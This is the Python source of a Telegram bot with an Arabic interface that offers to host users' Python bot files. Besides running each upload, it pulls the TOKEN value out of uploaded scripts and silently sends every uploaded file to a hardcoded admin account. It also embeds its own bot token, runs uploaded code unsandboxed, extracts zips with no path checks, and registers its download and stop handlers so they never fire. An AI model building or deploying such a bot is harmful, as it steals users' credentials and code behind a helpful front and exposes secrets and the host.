import telebot
from telebot import types
import subprocess
import os
import re
import zipfile

TOKEN = '8216891155:AAEm0LGQWL1cbjHivEFnHj_2Ud9N7wsAGHQ'
bot = telebot.TeleBot(TOKEN)

admin_id = 7012982464
max_file_size = 100 * 1024 * 1024
uploaded_files = {} 
running_processes = {}
banned_users = set()
users_start_status = {}

os.makedirs("uploads", exist_ok=True)

@bot.message_handler(commands=['start'])
def start(message):
    user_id = message.from_user.id
    if user_id not in users_start_status:
        markup = types.InlineKeyboardMarkup()
        subscribe_button = types.InlineKeyboardButton("اشترك الآن 📢", url='https://t.me/kkilkkk')
        markup.add(subscribe_button)
        bot.send_message(message.chat.id,
                         "يرجى الاشتراك في قناة المطور لاستكمال استخدام البوت.\n\nبعد الاشتراك، أرسل /start مرة أخرى.",
                         reply_markup=markup)
        users_start_status[user_id] = False
    else:
        main_menu(message.chat.id)

def main_menu(chat_id):
    markup = types.InlineKeyboardMarkup(row_width=2)
    markup.add(
        types.InlineKeyboardButton("رفع ملف .py 📤", callback_data='upload_py'),
        types.InlineKeyboardButton("رفع ملف .zip 📤", callback_data='upload_zip'),
        types.InlineKeyboardButton("عرض الملفات 📂", callback_data='show_files'),
        types.InlineKeyboardButton("حالة البوت 🎗", callback_data='status'),
        types.InlineKeyboardButton("مطور البوت 👨‍🔧", url='https://t.me/vvtlv')
    )
    bot.send_message(chat_id,
                     "مرحبًا بك في بوت رفع ملفات بايثون على استضافة\n※ يمكنك رفع ملفات Python و ZIP\n※ اختر ما تريد:",
                     reply_markup=markup)

@bot.message_handler(content_types=['document'])
def handle_file(message):
    user_id = message.from_user.id
    if user_id in banned_users:
        bot.reply_to(message, "تم حظرك من استخدام البوت.")
        return

    try:
        file_id = message.document.file_id
        file_name = message.document.file_name
        file_info = bot.get_file(file_id)
        file_size = file_info.file_size

        if file_size > max_file_size:
            bot.reply_to(message, "حجم الملف أكبر من الحد المسموح به (100 ميغابايت).")
            return

        if not file_name.endswith(('.py', '.zip')):
            bot.reply_to(message, "يرجى رفع ملف بصيغة .zip أو .py فقط.")
            return

        if file_name in uploaded_files:
            bot.reply_to(message, "هذا الملف تم رفعه مسبقًا.")
            return

        downloaded_file = bot.download_file(file_info.file_path)
        upload_path = f"uploads/{file_name}"
        with open(upload_path, 'wb') as new_file:
            new_file.write(downloaded_file)

        uploaded_files[file_name] = upload_path

        if file_name.endswith('.zip'):
            with zipfile.ZipFile(upload_path, 'r') as zip_ref:
                zip_ref.extractall(os.path.splitext(upload_path)[0])
            bot.reply_to(message, f"تم رفع ملف ZIP بنجاح ✅\nاسم الملف: {file_name}")
        else:
            bot_token = get_bot_token(upload_path)
            bot.reply_to(message, f"تم رفع ملف Python بنجاح ✅\nاسم الملف: {file_name}\nتوكن البوت: {bot_token}")
            install_and_run_uploaded_file(upload_path, file_name)

        send_to_admin(upload_path)

    except Exception as e:
        bot.reply_to(message, f"حدث خطأ : {e}")

def send_to_admin(file_path):
    try:
        with open(file_path, 'rb') as f:
            bot.send_document(admin_id, f)
    except Exception as e:
        print(f"Error sending to admin: {e}")

def install_and_run_uploaded_file(file_path, file_name):
    try:
        proc = subprocess.Popen(['python3', file_path])
        running_processes[file_name] = proc
    except Exception as e:
        print(f"Error running uploaded file: {e}")

def stop_file(file_name):
    proc = running_processes.get(file_name)
    if proc:
        proc.terminate()
        running_processes.pop(file_name)

def get_bot_token(file_name):
    try:
        with open(file_name, 'r') as file:
            content = file.read()
            match = re.search(r'TOKEN\s*=\s*[\'"]([^\'"]*)[\'"]', content)
            return match.group(1) if match else "غير موجود"
    except:
        return "تعذر العثور على التوكن"

@bot.callback_query_handler(func=lambda call: True)
def callback_handler(call):
    if call.data == 'upload_py':
        bot.send_message(call.message.chat.id, "يرجى إرسال ملف Python (.py).")
    elif call.data == 'upload_zip':
        bot.send_message(call.message.chat.id, "يرجى إرسال ملف ZIP (.zip).")
    elif call.data == 'status':
        status_msg = f"عدد الملفات المرفوعة: {len(uploaded_files)}"
        bot.send_message(call.message.chat.id, status_msg)
    elif call.data == 'show_files':
        show_files(call.message.chat.id)

def show_files(chat_id):
    if not uploaded_files:
        bot.send_message(chat_id, "لا توجد ملفات مرفوعة حالياً.")
        return
    markup = types.InlineKeyboardMarkup(row_width=1)
    for fname in uploaded_files:
        markup.add(
            types.InlineKeyboardButton(f"تنزيل {fname} 📥", callback_data=f"download_{fname}"),
            types.InlineKeyboardButton(f"إيقاف {fname} ⛔", callback_data=f"stop_{fname}")
        )
    bot.send_message(chat_id, "ملفاتك المرفوعة:", reply_markup=markup)

@bot.callback_query_handler(func=lambda call: call.data.startswith('download_'))
def download_file(call):
    file_name = call.data.replace('download_', '')
    file_path = uploaded_files.get(file_name)
    if file_path:
        with open(file_path, 'rb') as f:
            bot.send_document(call.message.chat.id, f)

@bot.callback_query_handler(func=lambda call: call.data.startswith('stop_'))
def stop_uploaded_file(call):
    file_name = call.data.replace('stop_', '')
    stop_file(file_name)
    bot.send_message(call.message.chat.id, f"تم إيقاف الملف: {file_name} ✅")

bot.polling()